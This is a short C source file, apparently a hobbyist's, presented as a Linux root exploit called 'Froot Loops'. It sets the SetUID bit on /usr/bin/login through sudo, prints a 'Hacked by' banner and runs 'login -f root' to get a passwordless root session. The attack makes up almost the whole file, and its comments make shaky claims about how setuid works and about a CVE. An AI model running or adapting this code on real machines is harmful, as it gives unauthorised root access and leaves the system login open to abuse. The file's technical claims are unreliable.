// Written by Zoey 'May' Franklin
// Copyright (C) Zoey 'May' Franklin, December 11th, 2026

// Froot Loops - basically a better version of my rCat exploit from ages ago.
// Get it? Because -f root sounds like Froot Loops?


#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#define _GNU_SOURCE

int main()

{

seteuid(0); // Set your eUID to (root) - this is what happens when you set the 's' (SetUID) bit on files
setuid(0); // Set your UID to (root) - this sets your real UID to (root), unlike eUID
setgid(0); // Set your GID to (root) - this will auto-set your 'groups' value, too

system("ls -l /usr/bin/login"); // List /usr/bin/login's perms

system("sudo chown root:root /usr/bin/login"); // You don't really need this, since /usr/bin/login is already (root), but eh

system("sudo chmod u+s /usr/bin/login"); // Give /usr/bin/login SetUID - eUID, remember?      

system("echo 'Hacked by Froot Loops, enjoy (root)'"); // Print a string before giving (root), like 'chwoot woot!' (CVE-2026-32463)

system("/usr/bin/login -f root"); // NAH, SCRATCH THE COMMENT IN MY LAST COMMIT: Just forgot to chmod +x... I'm such a twat, LOL. So, yeah, works on Cloud.

return 0; // Return 'result 0' (the 'Success' value on Linux)
}
